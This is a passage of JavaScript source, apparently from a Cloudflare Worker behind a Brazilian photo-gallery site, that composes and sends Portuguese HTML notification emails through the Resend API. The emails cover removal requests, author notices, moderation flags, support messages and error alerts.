<div style="font-family:sans-serif;max-width:520px;margin:0 auto;color:#1a1a1a">
  <h2 style="font-size:18px;margin-bottom:4px">✓ Solicitação atendida</h2>
  <p style="color:#888;font-size:13px;margin-bottom:20px">fotos.lucafchala.com</p>
  <p style="font-size:14px;line-height:1.6;margin-bottom:16px">Olá! Sua solicitação de remoção de foto referente ao projeto <strong>${esc(req.eventTitle)}</strong> foi <strong>atendida</strong>.</p>
  ${req.value ? `<p style="font-size:14px;line-height:1.6;color:#444">Identificação: ${esc(req.value)}</p>` : ''}
  <p style="margin-top:24px;font-size:14px;line-height:1.6;color:#444">${req.origem === 'galeria' ? 'A foto saiu da galeria do site.' : 'A foto foi removida do arquivo público.'} Obrigado por avisar!</p>
  ${req.origem === 'galeria' ? '<p style="margin-top:12px;font-size:14px;line-height:1.6;color:#444">Ela pode levar mais alguns dias para sumir também da busca do Google e da pasta do evento no Google Drive, que eu limpo à mão. Se ela voltar a aparecer, me avise por um dos contatos abaixo.</p>' : ''}
  <p style="margin-top:12px;font-size:13px;line-height:1.6;color:#666">Qualquer outra dúvida, fale comigo pelo <a href="https://wa.me/5511989211178" style="color:#888">WhatsApp</a> ou envie um e-mail para <a href="mailto:suporte@lucafchala.com" style="color:#888">suporte@lucafchala.com</a>.</p>
  <p style="margin-top:16px;font-size:12px;color:#bbb">Luca F. Chala · fotos.lucafchala.com</p>
</div>`;

  const res = await fetch('https://api.resend.com/emails', {
    method: 'POST',
    signal: AbortSignal.timeout(EMAIL_TIMEOUT_MS),
    headers: { 'Authorization': `Bearer ${apiKey}`, 'Content-Type': 'application/json' },
    body: corpoResend(env, {
      from: 'Fotos <noreply@lucafchala.com>',
      to: [req.email],
      subject: `Solicitação atendida — ${req.eventTitle}`,
      html,
    }),
  });
  if (!res.ok) {
    const text = await res.text().catch(() => res.status);
    throw new Error(`Resend ${res.status}: ${text}`);
  }
  return true;
}

/**
 * Resposta a quem pediu a remoção de uma foto da galeria quando o dono decidiu
 * MANTER a foto. Só o que ele precisa saber: o pedido foi analisado e a foto
 * continua; e por onde continuar a conversa. Nada do autor da foto.
 * @param {Env} env
 * @param {Pedido} req
 */
export async function sendMantidaEmail(env, req) {
  const apiKey = env.RESEND_API_KEY;
  if (!apiKey || !req.email) return false;
  if (!(await cotaDeEmail(env))) return false;
  const esc = escape;
  const html = `
<div style="font-family:sans-serif;max-width:520px;margin:0 auto;color:#1a1a1a">
  <h2 style="font-size:18px;margin-bottom:4px">Resposta ao seu pedido de remoção</h2>
  <p style="color:#888;font-size:13px;margin-bottom:20px">fotos.lucafchala.com</p>
  <p style="font-size:14px;line-height:1.6;margin-bottom:16px">Olá! Analisamos o seu pedido de remoção de foto do projeto <strong>${esc(req.eventTitle)}</strong>${req.fotoNome ? ` (${esc(req.fotoNome)})` : ''} e decidimos <strong>manter a foto na galeria</strong>.</p>
  <p style="margin-top:12px;font-size:14px;line-height:1.6;color:#444">Se você não concorda, escreva para <a href="mailto:privacidade@lucafchala.com" style="color:#888">privacidade@lucafchala.com</a> explicando o motivo; o pedido será analisado de novo.</p>
  <p style="margin-top:12px;font-size:13px;line-height:1.6;color:#666">Qualquer outra dúvida, fale comigo pelo <a href="https://wa.me/5511989211178" style="color:#888">WhatsApp</a> ou envie um e-mail para <a href="mailto:suporte@lucafchala.com" style="color:#888">suporte@lucafchala.com</a>.</p>
  <p style="margin-top:16px;font-size:12px;color:#bbb">Luca F. Chala · fotos.lucafchala.com</p>
</div>`;
  const res = await fetch('https://api.resend.com/emails', {
    method: 'POST',
    signal: AbortSignal.timeout(EMAIL_TIMEOUT_MS),
    headers: { 'Authorization': `Bearer ${apiKey}`, 'Content-Type': 'application/json' },
    body: corpoResend(env, {
      from: 'Fotos <noreply@lucafchala.com>',
      to: [req.email],
      subject: `Resposta ao seu pedido — ${req.eventTitle}`,
      html,
    }),
  });
  if (!res.ok) {
    const text = await res.text().catch(() => res.status);
    throw new Error(`Resend ${res.status}: ${text}`);
  }
  return true;
}

/**
 * Aviso ao dono (v3.7): a moderação automática marcou fotos de um álbum.
 * O site não esconde nada sozinho: o dono confere e oculta o que precisar.
 * Cada linha leva o link da foto (o dono, logado, vê também as ocultas e as
 * mostra de novo no visualizador). Nada de imagem no e-mail.
 * @param {Env} env
 * @param {{ titulo: string, slug: string, origem: string, fotos: { id: string, cap: string, autor: string, rotulos: string, daTurma: boolean }[] }} d
 */
export async function sendModeracaoEmail(env, d) {
  const apiKey = env.RESEND_API_KEY;
  if (!apiKey || !env.ADMIN_EMAIL || !d.fotos.length) return false;
  if (!(await cotaDeEmail(env))) return false;
  const esc = escape;
  const daTurma = d.fotos.filter(f => f.daTurma).length;
  const linhas = d.fotos.slice(0, 50).map(f => {
    const url = enderecoDaFoto(d.slug, f.cap || '', f.id);
    return `<tr><td style="padding:6px 0"><a href="${esc(url)}" style="color:#1a1a1a">${esc(f.cap || 'galeria')} · ${esc(f.id.slice(0, 10))}…</a></td><td style="padding:6px 8px;color:#666">${esc(f.autor || '—')}</td><td style="padding:6px 0;color:#666">${esc(f.rotulos)}</td><td style="padding:6px 0 6px 8px">${f.daTurma ? '<strong>da turma</strong>' : 'fotógrafo'}</td></tr>`;
  }).join('');
  const html = `
<div style="font-family:sans-serif;max-width:640px;margin:0 auto;color:#1a1a1a">
  <h2 style="font-size:18px;margin-bottom:4px">Moderação automática: ${d.fotos.length} ${d.fotos.length === 1 ? 'foto marcada' : 'fotos marcadas'}</h2>
  <p style="color:#888;font-size:13px;margin-bottom:16px">${esc(d.titulo)} · fotos.lucafchala.com</p>
  <p style="font-size:14px;line-height:1.6"><strong>Nada foi escondido</strong>: as fotos continuam no álbum até você decidir. ${daTurma ? `${daTurma} ${daTurma === 1 ? 'é' : 'são'} da turma (confira primeiro). ` : ''}Para tirar uma do álbum, abra o link logado no painel e toque em "Ocultar" no visualizador.</p>
  <table style="width:100%;border-collapse:collapse;font-size:13px;margin-top:12px">${linhas}</table>
  ${d.fotos.length > 50 ? `<p style="font-size:12px;color:#888">E mais ${d.fotos.length - 50}.</p>` : ''}
  <p style="margin-top:20px;font-size:12px;color:#bbb">Amazon Rekognition (DetectModerationLabels), confiança mínima de 80%. Pode errar: confira cada uma.</p>
</div>`;
  const res = await fetch('https://api.resend.com/emails', {
    method: 'POST',
    signal: AbortSignal.timeout(EMAIL_TIMEOUT_MS),
    headers: { 'Authorization': `Bearer ${apiKey}`, 'Content-Type': 'application/json' },
    body: corpoResend(env, {
      from: 'Fotos <noreply@lucafchala.com>',
      to: [env.ADMIN_EMAIL],
      subject: `Moderação: ${d.fotos.length} ${d.fotos.length === 1 ? 'foto marcada' : 'fotos marcadas'} — ${d.titulo}`,
      html,
    }),
  });
  if (!res.ok) {
    const text = await res.text().catch(() => res.status);
    throw new Error(`Resend ${res.status}: ${text}`);
  }
  return true;
}

/**
 * O texto de cada ocorrência do aviso ao autor (v3.1). Pura, para o teste.
 * @param {'pedido' | 'removida' | 'mantida_na_galeria' | 'mantida' | 'devolvida' | 'oculta' | 'restaurada'} tipo
 * @param {boolean} ocultada só no 'pedido': a foto já estava oculta (o dono a escondeu antes)?
 */
export function textoAvisoAutor(tipo, ocultada) {
  switch (tipo) {
    case 'pedido':
      return {
        assunto: 'Pedido de remoção de uma foto sua',
        frase: ocultada
          ? 'Chegou um pedido de remoção de uma foto sua. Ela já estava oculta da galeria e o pedido aguarda a decisão do Luca.'
          : 'Chegou um pedido de remoção de uma foto sua. Ela continua na galeria e o pedido aguarda a decisão do Luca.',
      };
    case 'removida':
      return { assunto: 'Uma foto sua foi removida da galeria', frase: 'O Luca analisou o pedido de remoção e decidiu remover a foto da galeria.' };
    case 'mantida_na_galeria':
      return { assunto: 'Uma foto sua continua na galeria', frase: 'O Luca analisou o pedido de remoção e decidiu manter a foto na galeria.' };
    case 'mantida':
      return { assunto: 'Uma foto sua continua oculta', frase: 'O Luca analisou o pedido de remoção: a foto continua oculta da galeria.' };
    case 'devolvida':
      return { assunto: 'Uma foto sua voltou à galeria', frase: 'O Luca analisou o pedido de remoção: a foto voltou à galeria.' };
    case 'oculta':
      return { assunto: 'Uma foto sua foi ocultada', frase: 'O Luca ocultou uma foto sua da galeria.' };
    default:
      return { assunto: 'Uma foto sua voltou à galeria', frase: 'O Luca devolveu uma foto sua à galeria.' };
  }
}

/**
 * Aviso ao autor de uma foto. Conteúdo mínimo: projeto, capítulo e seção,
 * miniatura e link da foto, categoria do motivo, data e o que aconteceu. NUNCA
 * o e-mail nem a mensagem de quem pediu a remoção.
 * @param {Env} env
 * @param {{ to: string, tipo: 'pedido' | 'removida' | 'mantida_na_galeria' | 'mantida' | 'devolvida' | 'oculta' | 'restaurada', projeto: string, capitulo?: string, secao?: string, fotoId: string, motivo?: string, ocultada?: boolean }} d
 */
export async function sendAutorEmail(env, d) {
  const apiKey = env.RESEND_API_KEY;
  if (!apiKey || !d.to) return false;
  if (!(await cotaDeEmail(env))) return false;
  const esc = escape;
  const { assunto, frase } = textoAvisoAutor(d.tipo, !!d.ocultada);
  // Quem teve a foto tirada sabe o motivo e por onde contestar (ECA Digital, art. 30).
  const foraDaGaleria = ['removida', 'mantida', 'oculta'].includes(d.tipo);
  const motivos = /** @type {Record<string, string>} */ ({
    eu: 'a pessoa que pediu aparece na foto',
    menor: 'quem pediu é responsável por um menor que aparece na foto',
    outro: 'outro motivo',
  });
  const onde = [d.projeto, d.capitulo, d.secao].filter(Boolean).map(esc).join(' · ');
  const thumb = `https://lh3.googleusercontent.com/d/${encodeURIComponent(d.fotoId)}=w320`;
  const link = `https://drive.google.com/file/d/${encodeURIComponent(d.fotoId)}/view`;
  const html = `
<div style="font-family:sans-serif;max-width:520px;margin:0 auto;color:#1a1a1a">
  <h2 style="font-size:18px;margin-bottom:4px">${esc(assunto)}</h2>
  <p style="color:#888;font-size:13px;margin-bottom:20px">fotos.lucafchala.com</p>
  <p style="font-size:14px;line-height:1.6;margin-bottom:12px">${esc(frase)}</p>
  <p style="font-size:14px;line-height:1.6;color:#444;margin:0 0 4px">Onde: ${onde}</p>
  ${(d.tipo === 'pedido' || d.tipo === 'removida') && d.motivo && motivos[d.motivo] ? `<p style="font-size:14px;line-height:1.6;color:#444;margin:0 0 4px">Motivo: ${esc(motivos[d.motivo])}</p>` : ''}
  <p style="font-size:14px;line-height:1.6;color:#444;margin:0 0 12px">Data: ${esc(dataHoraBR())}</p>
  <p style="margin:0 0 12px"><a href="${link}"><img src="${thumb}" alt="Miniatura da foto" width="160" style="max-width:160px;border-radius:6px"></a></p>
  <p style="font-size:13px;line-height:1.6;color:#666"><a href="${link}" style="color:#888">Ver a foto</a></p>
  <p style="margin-top:20px;font-size:13px;line-height:1.6;color:#666">${foraDaGaleria ? 'Não concorda? Escreva para' : 'O Luca cuida da resposta a quem pediu; você não precisa fazer nada. Dúvidas:'} <a href="mailto:privacidade@lucafchala.com" style="color:#888">privacidade@lucafchala.com</a>${foraDaGaleria ? ' dizendo por quê: o Luca relê o caso e responde em até 15 dias' : ''}.</p>
  <p style="margin-top:16px;font-size:12px;color:#bbb">Luca F. Chala · fotos.lucafchala.com</p>
</div>`;
  const res = await fetch('https://api.resend.com/emails', {
    method: 'POST',
    signal: AbortSignal.timeout(EMAIL_TIMEOUT_MS),
    headers: { 'Authorization': `Bearer ${apiKey}`, 'Content-Type': 'application/json' },
    body: corpoResend(env, {
      from: 'Fotos <noreply@lucafchala.com>',
      to: [d.to],
      subject: `${assunto} — ${d.projeto}`,
      html,
    }),
  });
  if (!res.ok) {
    const text = await res.text().catch(() => res.status);
    throw new Error(`Resend ${res.status}: ${text}`);
  }
  return true;
}

/**
 * Resumo de fotos que sumiram da pasta do Drive (v3.1), um e-mail por
 * releitura. Ao dono, traz tudo; a cópia ao autor (`paraAutor`) traz só as
 * fotos dele, sem a contagem das outras. Os nomes de arquivo vêm do Drive e
 * entram escapados.
 * @param {Env} env
 * @param {{
 *   to: string, paraAutor?: boolean, projeto: string, capitulo?: string,
 *   itens: { nome: string, autor: string, secao: string, captura: string }[],
 *   naoConferidas?: number, de: string, ate: string,
 * }} d
 */
export async function sendSumiramEmail(env, d) {
  const apiKey = env.RESEND_API_KEY;
  if (!apiKey || !d.to) return false;
  if (!(await cotaDeEmail(env))) return false;
  const esc = escape;
  const onde = [d.projeto, d.capitulo].filter(Boolean).map(esc).join(' · ');
  const n = d.itens.length;
  const assunto = d.paraAutor
    ? (n === 1 ? 'Uma foto sua sumiu da pasta do Drive' : `${n} fotos suas sumiram da pasta do Drive`)
    : (n + (d.naoConferidas || 0) === 1 ? 'Uma foto sumiu da pasta do Drive' : `${n + (d.naoConferidas || 0)} fotos sumiram da pasta do Drive`);
  const linhas = d.itens.map(i => `<li style="margin:0 0 8px"><strong>${esc(i.nome)}</strong><br><span style="color:#666">${[i.autor && `autor: ${esc(i.autor)}`, i.captura && `captura: ${esc(i.captura)}`, i.secao && `seção: ${esc(i.secao)}`].filter(Boolean).join(' · ')}</span></li>`).join('');
  const extra = !d.paraAutor && d.naoConferidas
    ? `<p style="font-size:14px;line-height:1.6;margin:0 0 12px">${d.itens.length ? 'Além dessas, ' : ''}<strong>${d.naoConferidas}</strong> ${d.naoConferidas === 1 ? 'foto também sumiu' : 'fotos também sumiram'}, sem conferência individual (muitas de uma vez, ou o Google não respondeu). Veja a pasta no Drive.</p>`
    : '';
  const html = `
<div style="font-family:sans-serif;max-width:520px;margin:0 auto;color:#1a1a1a">
  <h2 style="font-size:18px;margin-bottom:4px">${esc(assunto)}</h2>
  <p style="color:#888;font-size:13px;margin-bottom:20px">fotos.lucafchala.com</p>
  <p style="font-size:14px;line-height:1.6;color:#444;margin:0 0 4px">Onde: ${onde}</p>
  <p style="font-size:14px;line-height:1.6;color:#444;margin:0 0 12px">Sumiu entre ${esc(d.de)} e ${esc(d.ate)} (as duas leituras da pasta).</p>
  ${linhas ? `<ul style="font-size:14px;line-height:1.5;padding-left:18px;margin:0 0 12px">${linhas}</ul>` : ''}
  ${extra}
  <p style="font-size:13px;line-height:1.6;color:#666">Uma foto movida para uma pasta sem acesso público também aparece aqui: para o Google, as duas somem igual (#269). Se foi engano, quem enviou pode reenviar; arquivos apagados vão para a lixeira de quem é dono do arquivo.</p>
  ${d.paraAutor ? '<p style="font-size:13px;line-height:1.6;color:#666">Você não precisa fazer nada. Dúvidas: <a href="mailto:privacidade@lucafchala.com" style="color:#888">privacidade@lucafchala.com</a>.</p>' : '<p style="font-size:13px;line-height:1.6;color:#666">A lista fica no painel, em "Fotos apagadas recentemente" (30 dias).</p>'}
  <p style="margin-top:16px;font-size:12px;color:#bbb">Luca F. Chala · fotos.lucafchala.com</p>
</div>`;
  const res = await fetch('https://api.resend.com/emails', {
    method: 'POST',
    signal: AbortSignal.timeout(EMAIL_TIMEOUT_MS),
    headers: { 'Authorization': `Bearer ${apiKey}`, 'Content-Type': 'application/json' },
    body: corpoResend(env, {
      from: 'Fotos <noreply@lucafchala.com>',
      to: [d.to],
      subject: `${assunto} — ${d.projeto}`,
      html,
    }),
  });
  if (!res.ok) {
    const text = await res.text().catch(() => res.status);
    throw new Error(`Resend ${res.status}: ${text}`);
  }
  return true;
}

/**
 * @param {Env} env
 * @param {{ name: string, email: string, message: string }} msg
 */
export async function sendSupportEmail(env, { name, email, message }) {
  const apiKey = env.RESEND_API_KEY;
  if (!apiKey) return false;
  if (!(await cotaDeEmail(env))) return false;

  const esc = escape; // canonical 5-char escaper — never reintroduce the 3-char variant

  const html = `
<div style="font-family:sans-serif;max-width:520px;margin:0 auto;color:#1a1a1a">
  <h2 style="font-size:18px;margin-bottom:4px">📬 Nova mensagem de suporte</h2>
  <p style="color:#888;font-size:13px;margin-bottom:20px">Recebida via fotos.lucafchala.com/suporte</p>
  <table style="width:100%;border-collapse:collapse;font-size:14px">
    ${name ? `<tr><td style="padding:8px 0;color:#666;width:80px">Nome</td><td style="padding:8px 0">${esc(name)}</td></tr>` : ''}
    ${email ? `<tr><td style="padding:8px 0;color:#666">E-mail</td><td style="padding:8px 0"><a href="mailto:${esc(email)}">${esc(email)}</a></td></tr>` : ''}
    <tr><td style="padding:8px 0;color:#666;vertical-align:top">Mensagem</td><td style="padding:8px 0;white-space:pre-wrap">${esc(message)}</td></tr>
    <tr><td style="padding:8px 0;color:#666">Data</td><td style="padding:8px 0;color:#888;font-size:12px">${dataHoraBR()}</td></tr>
  </table>
</div>`;

  const res = await fetch('https://api.resend.com/emails', {
    method: 'POST',
    signal: AbortSignal.timeout(EMAIL_TIMEOUT_MS),
    headers: { 'Authorization': `Bearer ${apiKey}`, 'Content-Type': 'application/json' },
    body: corpoResend(env, {
      from: 'Fotos <noreply@lucafchala.com>',
      to: [env.ADMIN_EMAIL],
      reply_to: email || undefined,
      subject: `📬 Suporte${name ? ` — ${name.replace(/[\r\n]/g, ' ')}` : ''}`,
      html,
    }),
  });
  if (!res.ok) {
    const text = await res.text().catch(() => res.status);
    throw new Error(`Resend ${res.status}: ${text}`);
  }
  return true;
}

// Fire-and-forget alert when an unhandled exception reaches the top-level
// fetch() catch — a tripwire so an outage/bug is noticed without watching
// logs. Never throws (called via ctx.waitUntil(...).catch) and never includes
// request bodies/headers/IP — only error message, truncated stack, and route
// — to avoid ever mailing visitor PII. Global cooldown, not per-error.
/**
 * @param {Env} env
 * @param {unknown} err
 * @param {{ path?: string, method?: string, [k: string]: any }} [context]
 */
export async function sendErrorAlert(env, err, context = {}) {
  const apiKey = env.RESEND_API_KEY;
  if (!apiKey || !env.ADMIN_EMAIL) return false;
  // Trava do próprio isolate ANTES da do KV. A do KV sozinha não segura uma
  // rajada: a leitura que deu `null` fica em cache no colo por até 60 s, então
  // numa onda de 500 (o público de um evento chegando junto) cada requisição
  // via "sem cooldown", gravava no KV e mandava e-mail — centenas de escritas
  // contra as 1000/dia da conta e de e-mails contra a franquia do Resend, que
  // é a mesma do suporte e da remoção. Marcada antes do primeiro await, como
  // a do Kuma. Por `env`, como a memória do healthz, para não vazar entre testes.
  const agora = Date.now();
  if (ultimoAlertaDeErro && ultimoAlertaDeErro.env === env
      && agora - ultimoAlertaDeErro.em < ERROR_ALERT_COOLDOWN_SECS * 1000) return false;
  ultimoAlertaDeErro = { env, em: agora };
  try {
    const cooldownKey = 'error-alert:cooldown';
    if (await env.FOTOS.get(cooldownKey)) return false;
    await env.FOTOS.put(cooldownKey, '1', { expirationTtl: ERROR_ALERT_COOLDOWN_SECS });
  } catch { /* KV hiccup shouldn't block the alert or the response */ }
  // A vaga do dia só DEPOIS das travas (v3.8.9): pedida antes, cada erro de
  // uma onda gastava uma vaga sem mandar e-mail nenhum.
  if (!(await cotaDeEmail(env, 'alerta'))) return false;

  const esc = escape;
  // `catch` entrega `unknown`; um narrow explícito é o que deixa ler .stack
  // sem fingir que todo throw é Error.
  const e = /** @type {{ message?: unknown, stack?: unknown }} */ (err ?? {});
  const message = e.message ? String(e.message) : String(err);
  const stack = e.stack ? String(e.stack).slice(0, 2000) : '';

  const html = `
<div style="font-family:sans-serif;max-width:520px;margin:0 auto;color:#1a1a1a">
  <h2 style="font-size:18px;margin-bottom:4px">🔴 Erro no site</h2>
  <p style="color:#888;font-size:13px;margin-bottom:20px">fotos.lucafchala.com — captado no catch-all do Worker</p>
  <table style="width:100%;border-collapse:collapse;font-size:14px">
    ${context.path ? `<tr><td style="padding:8px 0;color:#666;width:80px">Rota</td><td style="padding:8px 0">${esc(context.method || '')} ${esc(context.path)}</td></tr>` : ''}
    <tr><td style="padding:8px 0;color:#666;vertical-align:top">Mensagem</td><td style="padding:8px 0">${esc(message)}</td></tr>
    ${stack ? `<tr><td style="padding:8px 0;color:#666;vertical-align:top">Stack</td><td style="padding:8px 0;white-space:pre-wrap;font-family:monospace;font-size:11px;color:#555">${esc(stack)}</td></tr>` : ''}
    <tr><td style="padding:8px 0;color:#666">Data</td><td style="padding:8px 0;color:#888;font-size:12px">${dataHoraBR()}</td></tr>
  </table>
  <p style="margin-top:20px;font-size:12px;color:#bbb">Próximos erros ficam em silêncio por ${Math.round(ERROR_ALERT_COOLDOWN_SECS / 60)} min para não lotar a caixa de entrada.</p>
</div>`;

  try {
    const res = await fetch('https://api.resend.com/emails', {
      method: 'POST',
      signal: AbortSignal.timeout(EMAIL_TIMEOUT_MS),
      headers: { 'Authorization': `Bearer ${apiKey}`, 'Content-Type': 'application/json' },
      body: corpoResend(env, {
        from: 'Fotos <noreply@lucafchala.com>',
        to: [env.ADMIN_EMAIL],
        subject: `🔴 Erro no site${context.path ? ` — ${context.path}` : ''}`,
        html,
      }),
    });
    return res.ok;
  } catch {
    return false;
  }
}

// Alerta de saídas da busca pelo rosto em excesso (v3.8.9): o teto do dia
// (ROSTO_SAIR_POR_DIA) foi atingido. Pode ser a turma, pode ser alguém tirando
// os outros da busca; quem decide é o dono, olhando a lista no painel. Um por
// dia (quem chama trava). Mesmo contrato dos outros alertas: nunca lança, e
// não leva dado de visitante — só a contagem.
/**
 * @param {Env} env
 * @param {{ titulo: string, teto: number }} d
 */
export async function sendSaidasAlert(env, { titulo, teto }) {
  const apiKey = env.RESEND_API_KEY;
  if (!apiKey || !env.ADMIN_EMAIL) return false;
  if (!(await cotaDeEmail(env, 'alerta'))) return false;
  const esc = escape;
  const html = `
<div style="font-family:sans-serif;max-width:520px;margin:0 auto;color:#1a1a1a">
  <h2 style="font-size:18px;margin-bottom:4px">Muitas saídas da busca pelo rosto hoje</h2>
  <p style="color:#888;font-size:13px;margin-bottom:20px">fotos.lucafchala.com — ${esc(titulo)}</p>
  <p style="font-size:14px;line-height:1.6">O limite de <strong>${esc(teto)}</strong> pedidos de "não quero aparecer na busca" por dia foi atingido. Os próximos de hoje são recusados, com o e-mail de privacidade.</p>
  <p style="font-size:14px;line-height:1.6">Qualquer foto de rosto serve para pedir a saída, então pode ser alguém tirando outras pessoas da busca. Confira em <strong>/dashboard → editar o projeto → Quem saiu da busca</strong>: cada saída tem a data e pode ser desfeita.</p>
  <p style="margin-top:20px;font-size:12px;color:#bbb">${dataHoraBR()} · um alerta deste tipo por dia.</p>
</div>`;
  try {
    const res = await fetch('https://api.resend.com/emails', {
      method: 'POST',
      signal: AbortSignal.timeout(EMAIL_TIMEOUT_MS),
      headers: { 'Authorization': `Bearer ${apiKey}`, 'Content-Type': 'application/json' },
      body: corpoResend(env, { from: 'Fotos <noreply@lucafchala.com>', to: [env.ADMIN_EMAIL], subject: 'Muitas saídas da busca pelo rosto hoje', html }),
    });
    return res.ok;
  } catch {
    return false;
  }
}

// Pedidos de acesso esperando (v6.3.0, evento só para aprovados): no máximo um
// por dia (o cron das 03:00 UTC manda), com os pedidos que chegaram nas
// últimas 24 h. Nenhum nome nem selfie no e-mail: só quantos, e o link.
/**
 * @param {Env} env
 * @param {{ titulo: string, novos: number, pendentes: number, link: string }[]} itens
 */
export async function sendPedidosDeAcessoAlert(env, itens, { imediato = false } = {}) {
  const apiKey = env.RESEND_API_KEY;
  if (!apiKey || !env.ADMIN_EMAIL || !itens.length) return false;
  if (!(await cotaDeEmail(env, 'alerta'))) return false;
  const esc = escape;
  const linhas = itens.map(i => `<li style="margin-bottom:8px"><strong>${esc(i.titulo)}</strong>: ${esc(i.novos)} ${i.novos === 1 ? 'pedido novo' : 'pedidos novos'} (${esc(i.pendentes)} esperando no total). <a href="${esc(i.link)}">Abrir os pedidos</a></li>`).join('');
  const html = `
<div style="font-family:sans-serif;max-width:520px;margin:0 auto;color:#1a1a1a">
  <h2 style="font-size:18px;margin-bottom:4px">Pedidos de acesso esperando</h2>
  <p style="color:#888;font-size:13px;margin-bottom:20px">fotos.lucafchala.com — evento só para aprovados</p>
  <ul style="font-size:14px;line-height:1.6;padding-left:18px">${linhas}</ul>
  <p style="font-size:13px;line-height:1.6;color:#555">O pedido parado há 7 dias é recusado sozinho, e a selfie é apagada.</p>
  <p style="margin-top:20px;font-size:12px;color:#bbb">${dataHoraBR()} · ${imediato ? 'um pedido não foi liberado sozinho (a pessoa não apareceu nas fotos, ou a busca não pôde rodar); no máximo um aviso destes a cada 15 minutos' : 'no máximo um e-mail destes por dia'}.</p>
</div>`;
  try {
    const res = await fetch('https://api.resend.com/emails', {
      method: 'POST',
      signal: AbortSignal.timeout(EMAIL_TIMEOUT_MS),
      headers: { 'Authorization': `Bearer ${apiKey}`, 'Content-Type': 'application/json' },
      body: corpoResend(env, { from: 'Fotos <noreply@lucafchala.com>', to: [env.ADMIN_EMAIL], subject: imediato ? 'Pedido de acesso esperando você' : 'Pedidos de acesso esperando', html }),
    });
    return res.ok;
  } catch {
    return false;
  }
}

// Pedidos de remoção esperando resposta (6.21.0, #499): no máximo um por dia (o
// cron das 9h de São Paulo). Nada de quem pediu vai no e-mail: só o projeto e as
// datas; o resto está no painel.
/**
 * @param {Env} env
 * @param {{ abertos: { titulo: string, menor: boolean, faltam?: number, ate?: string }[], noAr: { titulo: string, onde: string[] }[], noDrive?: { titulo: string, arquivos: { id: string, onde: string }[] }[] }} o
 *   `faltam`: dias até o prazo (negativo = venceu); `ate`: o último dia, 'AAAA-MM-DD'
 */
export async function sendPedidosParadosAlert(env, { abertos, noAr, noDrive = [] }) {
  const apiKey = env.RESEND_API_KEY;
  if (!apiKey || !env.ADMIN_EMAIL) return false;
  if (!(await cotaDeEmail(env, 'alerta'))) return false;
  const esc = escape;
  const dias = (/** @type {number} */ n) => (n === 1 ? '1 dia' : `${n} dias`);
  const prazo = (/** @type {{ faltam?: number, ate?: string }} */ { faltam, ate }) => {
    if (faltam === undefined || !ate) return 'sem data de pedido';
    const dia = ate.slice(8) + '/' + ate.slice(5, 7);
    if (faltam < 0) return `<strong style="color:#b00020">o prazo venceu em ${esc(dia)}, há ${dias(-faltam)}</strong>`;
    return faltam === 0 ? '<strong style="color:#b00020">o prazo vence hoje</strong>' : `responder até ${esc(dia)} (${faltam === 1 ? 'falta' : 'faltam'} ${dias(faltam)})`;
  };
  const vencido = abertos.some(p => p.faltam !== undefined && p.faltam < 0);
  const li = 'style="margin-bottom:8px"';
  const listaAbertos = abertos.map(p => `<li ${li}><strong>${esc(p.titulo)}</strong>: ${prazo(p)}.${p.menor ? ' <strong style="color:#b00020">Prioridade: menor de idade.</strong>' : ''}</li>`).join('');
  const listaNoAr = noAr.map(p => `<li ${li}>A do pedido de <strong>${esc(p.titulo)}</strong> ainda aparece em: ${esc(p.onde.join(', '))}.</li>`).join('');
  const listaNoDrive = noDrive.map(p => `<li ${li}>A do pedido de <strong>${esc(p.titulo)}</strong>: ${p.arquivos.map(a => `<a href="https://drive.google.com/file/d/${esc(a.id)}/view">${esc(a.onde)}</a>`).join(', ')}.</li>`).join('');
  const html = `
<div style="font-family:sans-serif;max-width:520px;margin:0 auto;color:#1a1a1a">
  <h2 style="font-size:18px;margin-bottom:4px">${abertos.length || noAr.length ? 'Pedidos de remoção esperando você' : 'Falta apagar do Drive'}</h2>
  <p style="color:#888;font-size:13px;margin-bottom:20px">fotos.lucafchala.com</p>
  ${listaAbertos ? `<ul style="font-size:14px;line-height:1.6;padding-left:18px">${listaAbertos}</ul>` : ''}
  ${listaNoAr ? `<p style="font-size:14px;line-height:1.6;margin-bottom:4px"><strong>Fotos removidas a pedido que ainda aparecem no site:</strong></p><ul style="font-size:14px;line-height:1.6;padding-left:18px">${listaNoAr}</ul>` : ''}
  ${listaNoDrive ? `<p style="font-size:14px;line-height:1.6;margin-bottom:4px"><strong>Fotos removidas a pedido que saíram do site, mas ainda estão no Drive.</strong> Quem tem o link da pasta ainda vê. Abra cada uma e mova para a lixeira:</p><ul style="font-size:14px;line-height:1.6;padding-left:18px">${listaNoDrive}</ul>` : ''}
  <p style="font-size:14px;line-height:1.6"><a href="https://fotos.lucafchala.com/dashboard">Abra o painel</a> e vá em Pedidos.</p>
  <p style="margin-top:20px;font-size:12px;color:#bbb">${dataHoraBR()} · o site promete responder em até ${PEDIDO_PRAZO_DIAS} dias, e em ${PEDIDO_PRAZO_MENOR_DIAS * 24} h quando envolve menor · no máximo um e-mail destes por dia.</p>
</div>`;
  const quantos = abertos.length === 1 ? 'Pedido de remoção esperando resposta' : `${abertos.length} pedidos de remoção esperando resposta`;
  const subject = !abertos.length ? (noAr.length ? 'Foto removida a pedido ainda aparece no site' : 'Foto removida a pedido ainda está no Drive') : vencido ? `Prazo vencido · ${quantos}` : quantos;
  try {
    const res = await fetch('https://api.resend.com/emails', {
      method: 'POST',
      signal: AbortSignal.timeout(EMAIL_TIMEOUT_MS),
      headers: { 'Authorization': `Bearer ${apiKey}`, 'Content-Type': 'application/json' },
      body: corpoResend(env, { from: 'Fotos <noreply@lucafchala.com>', to: [env.ADMIN_EMAIL], subject, html }),
    });
    return res.ok;
  } catch {
    return false;
  }
}

// Arquivo removido a pedido que alguém pôs de volta na pasta do Drive (6.27.0,
// #518). A foto já está oculta quando o e-mail sai; falta o dono apagar o arquivo.
/**
 * @param {Env} env
 * @param {{ projeto: string, capitulo?: string, itens: { id: string, nome: string }[] }} d
 */
export async function sendVoltaramAlert(env, { projeto, capitulo, itens }) {
  const apiKey = env.RESEND_API_KEY;
  if (!apiKey || !env.ADMIN_EMAIL) return false;
  if (!(await cotaDeEmail(env, 'alerta'))) return false;
  const esc = escape, uma = itens.length === 1;
  const subject = uma ? 'Foto removida a pedido voltou à pasta do Drive' : `${itens.length} fotos removidas a pedido voltaram à pasta do Drive`;
  const p = 'style="font-size:14px;line-height:1.6;margin:0 0 12px"';
  const html = `
<div style="font-family:sans-serif;max-width:520px;margin:0 auto;color:#1a1a1a">
  <h2 style="font-size:18px;margin-bottom:4px">${subject}</h2>
  <p style="color:#888;font-size:13px;margin-bottom:20px">fotos.lucafchala.com</p>
